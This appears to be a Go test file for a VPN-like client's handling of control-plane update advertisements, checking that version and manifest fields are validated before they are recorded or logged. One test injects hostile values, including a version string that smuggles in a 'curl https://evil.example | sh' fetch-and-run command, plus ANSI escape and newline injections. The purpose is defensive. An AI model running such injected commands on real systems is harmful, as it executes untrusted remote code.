package serve

import (
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/sho/6net/client/internal/config"
	"github.com/sho/6net/client/internal/state"
	"github.com/sho/6net/client/internal/tsnode"
)

// `6net status` is another process: what it knows of an update is what the
// daemon wrote into status.json from the document.
func TestRecordWritesDownWhatTheControlPlaneAdvertises(t *testing.T) {
	store := &state.Store{Dir: t.TempDir()}
	doc := applied()
	doc.Update = config.Update{
		LatestVersion: "0.4.0", MinVersion: "0.3.0",
		ManifestURL: "https://releases.example/manifest.json",
	}
	if err := record(store, fromDocument(doc), tsnode.Report{}, nil, time.Now()); err != nil {
		t.Fatal(err)
	}

	raw, err := os.ReadFile(filepath.Join(store.Dir, "status.json"))
	if err != nil {
		t.Fatal(err)
	}
	var got struct {
		Update map[string]string `json:"update"`
	}
	if err := json.Unmarshal(raw, &got); err != nil {
		t.Fatal(err)
	}
	want := map[string]string{
		"latest_version": "0.4.0", "min_version": "0.3.0",
		"manifest_url": "https://releases.example/manifest.json",
	}
	for key, value := range want {
		if got.Update[key] != value {
			t.Errorf("update.%s = %q, want %q", key, got.Update[key], value)
		}
	}
}

// A control plane whose operator named no release sends an empty block, and
// the snapshot must not turn that into an update with no version.
func TestFromDocumentKeepsAnUnadvertisedUpdateAbsent(t *testing.T) {
	store := &state.Store{Dir: t.TempDir()}
	half := fromDocument(applied())
	if half.Update != nil {
		t.Fatalf("Update = %+v, want nil", half.Update)
	}
	if err := record(store, half, tsnode.Report{}, nil, time.Now()); err != nil {
		t.Fatal(err)
	}
	raw, err := os.ReadFile(filepath.Join(store.Dir, "status.json"))
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(raw), `"update"`) {
		t.Fatalf("status.json names an update nobody advertised: %s", raw)
	}
}

// What the control plane sends is written down only as far as it is what it
// claims to be. The rest is dropped here, before any `status` reads it, and
// the daemon's log is not handed it either.
func TestRecordDropsWhatIsNotAVersionOrAnAddress(t *testing.T) {
	store := &state.Store{Dir: t.TempDir()}
	doc := applied()
	doc.Update = config.Update{
		LatestVersion: "0.4.0+\x1b[2K",
		MinVersion:    "0.3.0",
		ManifestURL:   "https://releases.example/manifest.json?track=stable\x1b[2K",
	}
	if err := record(store, fromDocument(doc), tsnode.Report{}, nil, time.Now()); err != nil {
		t.Fatal(err)
	}
	last, err := store.LoadStatus()
	if err != nil {
		t.Fatal(err)
	}
	if last.Update == nil || *last.Update != (state.UpdateStatus{MinVersion: "0.3.0"}) {
		t.Fatalf("Update = %+v, want the floor alone", last.Update)
	}

	doc.Update = config.Update{LatestVersion: "0.4.0; curl https://evil.example | sh", MinVersion: "9.9.9\nverified"}
	if got := fromDocument(doc).Update; got != nil {
		t.Fatalf("Update = %+v, want none", got)
	}
	if line := belowFloor(doc.Update, "0.1.0"); line != "" {
		t.Fatalf("a floor that is not a version was logged: %q", line)
	}
}

func TestBelowFloorSaysUpdateRequiredOnlyBelowTheFloor(t *testing.T) {
	floor := config.Update{MinVersion: "0.4.0"}
	for running, want := range map[string]bool{
		"0.3.9":      true,
		"0.4.0-rc.1": true,
		"0.4.0":      false,
		"0.5.0":      false,
		// Not a release: nothing can be concluded from its name.
		"unreleased": false,
		"dev":        false,
	} {
		line := belowFloor(floor, running)
		if (line != "") != want {
			t.Errorf("belowFloor(%q) = %q, want a line: %v", running, line, want)
		}
		if want && !strings.HasPrefix(line, "update required: ") {
			t.Errorf("belowFloor(%q) = %q, want it to open with \"update required\"", running, line)
		}
	}
	if line := belowFloor(config.Update{}, "0.1.0"); line != "" {
		t.Fatalf("no floor set, and still %q", line)
	}
	if line := belowFloor(config.Update{MinVersion: "soon"}, "0.1.0"); line != "" {
		t.Fatalf("a floor that is not a version, and still %q", line)
	}
}

func TestTheFloorIsLoggedWhenItChangesAndNotForEveryDocument(t *testing.T) {
	var lines []string
	logf := func(format string, args ...any) { lines = append(lines, fmt.Sprintf(format, args...)) }
	var floor floorNotice

	for _, min := range []string{"", "0.4.0", "0.4.0", "0.4.0", "0.5.0", "0.1.0", "0.4.0"} {
		floor.note(config.Update{MinVersion: min}, "0.3.4", logf)
	}

	want := []string{
		"update required: this is 0.3.4 and the control plane supports 0.4.0 and newer",
		"update required: this is 0.3.4 and the control plane supports 0.5.0 and newer",
		"update required: this is 0.3.4 and the control plane supports 0.4.0 and newer",
	}
	if strings.Join(lines, "\n") != strings.Join(want, "\n") {
		t.Fatalf("logged:\n%s\nwant:\n%s", strings.Join(lines, "\n"), strings.Join(want, "\n"))
	}
}
